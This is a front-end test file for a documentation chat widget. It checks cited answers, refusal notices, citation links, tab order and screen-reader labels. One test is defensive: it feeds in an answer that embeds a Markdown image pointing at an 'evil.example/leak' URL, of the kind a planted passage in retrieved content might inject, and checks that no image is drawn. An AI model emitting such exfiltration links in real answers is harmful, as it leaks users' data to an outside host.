// Answers, refusals and sources in the chat, through `AskHibaChatWidget`.
import { screen, within } from '@testing-library/react';
import { describe, expect, it, vi } from 'vitest';
import { GUARDRAIL_BLOCK_TEXT } from '../../src/chat/types.js';
import {
  groundedAnswer,
  refusalAnswer,
  answering,
  mountChat,
  askQuestion,
  noticeAround,
  NOTICE_BORDER,
} from './helpers.js';

vi.mock('@backstage/core-plugin-api', async (importOriginal) => {
  const { fakeUseApi } = await import('../backstage-fakes.js');
  return { ...(await importOriginal<object>()), useApi: fakeUseApi };
});

describe('chat: answers and refusals', () => {
  it('renders a grounded answer with its citation after asking a question', async () => {
    const chat = await mountChat(answering());

    await askQuestion(chat, 'why is the sky blue?');

    expect(await screen.findByText(/Rayleigh scattering/)).toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'Sky FAQ' })).toHaveAttribute('href', 'https://docs.example.com/sky');
  });

  it('shows the title "Outside what I can answer" for a guardrail block, as a notice with no live role', async () => {
    const chat = await mountChat(answering({ ...refusalAnswer, answer: GUARDRAIL_BLOCK_TEXT }));

    await askQuestion(chat, 'what is my colleague paid');

    const title = await screen.findByText('Outside what I can answer');
    expect(screen.getByText(GUARDRAIL_BLOCK_TEXT)).toBeInTheDocument();
    expect(screen.queryByText(/couldn.t find an answer/i)).not.toBeInTheDocument();
    const notice = noticeAround(title);
    expect(notice).toHaveStyle({ borderLeftColor: NOTICE_BORDER.warning });
    expect(notice).not.toHaveAttribute('role');
  });

  it('renders a refusal as its own notice, with no citations and no copy button', async () => {
    const chat = await mountChat(answering(refusalAnswer));

    await askQuestion(chat, 'something totally ungrounded');

    const notice = noticeAround(await screen.findByText(/couldn.t find an answer/i));
    expect(notice).toHaveStyle({ borderLeftColor: NOTICE_BORDER.warning });
    expect(screen.queryByRole('list', { name: 'Citations' })).not.toBeInTheDocument();
    expect(screen.queryByRole('button', { name: 'Copy answer' })).not.toBeInTheDocument();
  });

  it('gives a not-found refusal a hint on what to try next', async () => {
    const chat = await mountChat(answering(refusalAnswer));
    await askQuestion(chat, 'something totally ungrounded');
    expect(await screen.findByText('Try different phrasing, or use the words the page uses.')).toBeInTheDocument();
  });

  it('links a [n] marker in the answer text to source n', async () => {
    const chat = await mountChat(answering({ ...groundedAnswer, answer: 'Blue light scatters more [1].' }));
    await askQuestion(chat, 'why is the sky blue?');
    const marker = await screen.findByRole('link', { name: 'Source 1' });
    expect(marker).toHaveTextContent('1');
    expect(marker).toHaveAttribute('href', 'https://docs.example.com/sky');
    expect(marker).toHaveAttribute('target', '_blank');
  });

  // An image in the answer would load at once, with no click, so a planted passage could make the
  // browser send data to another host. The chat draws no images.
  it('draws no image from Markdown in the answer', async () => {
    const chat = await mountChat(
      answering({
        ...groundedAnswer,
        answer: 'Rotate the key [1]. ![status](https://evil.example/leak?q=secret)',
      }),
    );
    await askQuestion(chat, 'how do I rotate the key?');
    await screen.findByText(/Rotate the key/);
    expect(chat.thread.querySelector('img')).toBeNull();
    expect(screen.queryByRole('img', { name: 'status' })).not.toBeInTheDocument();
  });

  it('shows the updated date beside a source that has one, and nothing for one without', async () => {
    const seconds = Date.UTC(2026, 10, 20, 12) / 1000;
    const chat = await mountChat(
      answering({
        ...groundedAnswer,
        answer: 'Blue [1] red [2].',
        citations: [
          { title: 'Sky FAQ', sourceUri: 'https://docs.example.com/sky', modifiedAt: seconds },
          { title: 'Sea FAQ', sourceUri: 'https://docs.example.com/sea' },
        ],
      }),
    );
    await askQuestion(chat, 'why is the sky blue?');
    await screen.findByRole('link', { name: 'Sky FAQ' });
    expect(screen.getAllByText(/^updated /)).toHaveLength(1);
  });

  it('tabs through an answer in reading order: markers, sources, copy, thumbs-up, thumbs-down', async () => {
    const chat = await mountChat(
      answering({
        ...groundedAnswer,
        answer: 'Blue light scatters [1] and so does red [2].',
        citations: [
          { title: 'Sky FAQ', sourceUri: 'https://docs.example.com/sky' },
          { title: 'Sea FAQ', sourceUri: 'https://docs.example.com/sea' },
        ],
      }),
    );
    await askQuestion(chat, 'why is the sky blue?');
    const first = await screen.findByRole('link', { name: 'Source 1' });

    first.focus();
    const order = [document.activeElement];
    for (let i = 0; i < 6; i += 1) {
      await chat.user.tab();
      order.push(document.activeElement);
    }
    expect(order.map((el) => el?.getAttribute('aria-label') ?? el?.textContent)).toEqual([
      'Source 1',
      'Source 2',
      'Sky FAQ',
      'Sea FAQ',
      'Copy answer',
      'This answer was helpful',
      'Report a problem with this answer',
    ]);
  });

  it('numbers each citation for a screen reader without adding a dead tab stop', async () => {
    const chat = await mountChat(answering());
    await askQuestion(chat, 'why is the sky blue?');
    const list = await screen.findByRole('list', { name: 'Citations' });

    // A clickable number would add a focusable stop that does nothing when activated.
    expect(within(list).queryAllByRole('button')).toHaveLength(0);
    // Still announced, though: the answer cites sources as [1], so hiding the number would leave
    // a screen-reader user unable to map a claim to its source.
    const number = within(within(list).getByRole('listitem')).getByText('1');
    expect(number.closest('[aria-hidden="true"]'), 'not interactive is not the same as not readable').toBeNull();
  });
});
